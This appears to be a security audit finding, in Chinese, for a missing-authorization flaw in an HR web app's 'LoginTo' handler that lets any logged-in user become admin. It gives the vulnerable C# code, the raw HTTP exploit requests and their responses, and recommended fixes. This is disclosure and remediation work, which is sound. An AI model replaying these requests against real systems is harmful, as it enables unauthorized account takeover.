# C-2 `LoginTo` 无鉴权强制登录提权

| 项 | 值 |
|---|---|
| **严重性** | Critical (CVSS 3.1 估算 8.8 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`) |
| **漏洞类型** | CWE-269 权限管理不当 / CWE-862 缺失授权 |
| **前置条件** | 持有**任意**已登录账号的会话（含最低权限账号） |
| **影响** | 一条请求把任意低权限用户变成 `admin`，无需口令 |
| **位置** | `src/www.Controllers/Data.cs:222-231` |
| **PCAP** | `pcap/C2-loginto-privesc.pcapng`（17.6 KB） |
| **执行日志** | `pcap/C2-loginto-privesc.log` |
| **重放脚本** | `probe_C2.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`Data.cs:222-231`：

```csharp
case "LoginTo":
{
    Staff staff = new Staff();
    StrClass strClass = sc;
    // Data 就是要"切换到的用户名"，来自攻击者
    Staff.Obj_Staff obj_Staff =
        strClass.JsonToObj<Staff.Obj_Staff>(await staff.Get_Content(Data));

    // 直接给这个 token 换上目标身份
    await sc.Set_A_Cache("HRTL_User", obj_Staff.UserName + "$,$" + obj_Staff.Name);
    str = "OK";
    break;
}
```

三个致命点：

1. **不校验密码** —— `Get_Content(Data)` 只是按用户名从缓存里查一条员工记录；
2. **不校验调用者身份** —— 没有 `if (await sc.Get_UserName() == "admin")`；整个 `Data.ashx` 的唯一门禁只是"已登录"（`Data.cs:79`）；
3. **不校验目标账号状态** —— 连 `AccountStatus='停用'`、`Del=1` 都不看。

`FormName` 由客户端自由指定，`LoginTo` 就在 `Data.ashx` 的 `switch` 分支里，不需要进任何特定页面。

## 2. 正常用途（说明这是"被误用"而非死代码）

前端确实调用它 —— `HRTL_M/assets/EmployeeAccountManage-*.js`：

```javascript
l1 = e => {
  A1({FormName:"LoginTo", Data:e.UserName}).then(a => {
    a === "OK" ? (window.location.replace(`index.aspx?...`)) : o.fail("强制登陆失败")
  })
}
// 调用点 UI 文案："确定要强制登录该账号吗？"
```

即：这是管理员在"员工账号管理"页的**强制登录**功能，前端做了权限隐藏，后端**完全信任前端**。

## 3. 利用与证据

PCAP 中三次 POST 全部打向 `/AJAX/Data.ashx`，同一个 Cookie `c2lowtok`：

```http
# ① 提权前，确认自己是低权限
POST /AJAX/Data.ashx HTTP/1.1
Cookie: userToken=c2lowtok
User-Agent: C2/1.0

FormName=Index&Data=M
```

```json
{"User":{"UserName":"c2low","AccountStatus":"启用","Name":"C2低权限", ...}}
```

```http
# ② 一条请求完成提权
POST /AJAX/Data.ashx HTTP/1.1
Cookie: userToken=c2lowtok
User-Agent: C2/1.0

FormName=LoginTo&Data=admin
```

```
OK
```

```json
# ③ 同一 Cookie，身份已变成 admin
{"User":{"UserName":"admin","AccountStatus":"启用","Name":"管理员",
         "SystemMessage":"Message1,Message2", ...}}
```

PCAP 中三次请求体的实际解码：

```
/AJAX/Data.ashx   FormName=Index    Data=M
/AJAX/Data.ashx   FormName=LoginTo  Data=admin
/AJAX/Data.ashx   FormName=Index    Data=M
```

## 4. 危害

- **权限模型整体失效**：任何能登录的人（含离职前拿到会话的人、任何 API 客户端、任何被窃 token 的使用者）都是超级管理员；
- 与 **C-1**（任意读）、**C-7**（任意写）、**C-5**（堆叠注入）叠加后，攻击者拥有数据库与文件系统的完全控制；
- 审计上极隐蔽：只产生一次普通 `Data.ashx` 请求，日志里没有"提权"字样。

## 5. 修复

最小修复（立即上线）：

```csharp
case "LoginTo":
{
    if (await sc.Get_UserName() != "admin")
    {
        sc.Log("拒绝非管理员调用 LoginTo: " + await sc.Get_UserName());
        return "No";
    }
    // 且目标账号必须启用、未删除
    ...
}
```

彻底修复建议：

- **删除该接口**。"强制登录他人账号"本身就是高风险设计；若业务确需"代客处理"，应改为**带审计的临时授权**（生成一次性、限时的 impersonation token，记录 `发起人/目标/时间/原因`，并在 UI 上显著提示当前处于代操作状态）；
- 在 `Data.ashx` 的 `switch` 前建立**显式的命令级授权表**（`FormName+Command → 所需角色`），而不是靠"已登录"这一个布尔值；
- 所有管理类命令统一要求 `admin` 并在服务端二次校验，不依赖前端隐藏。
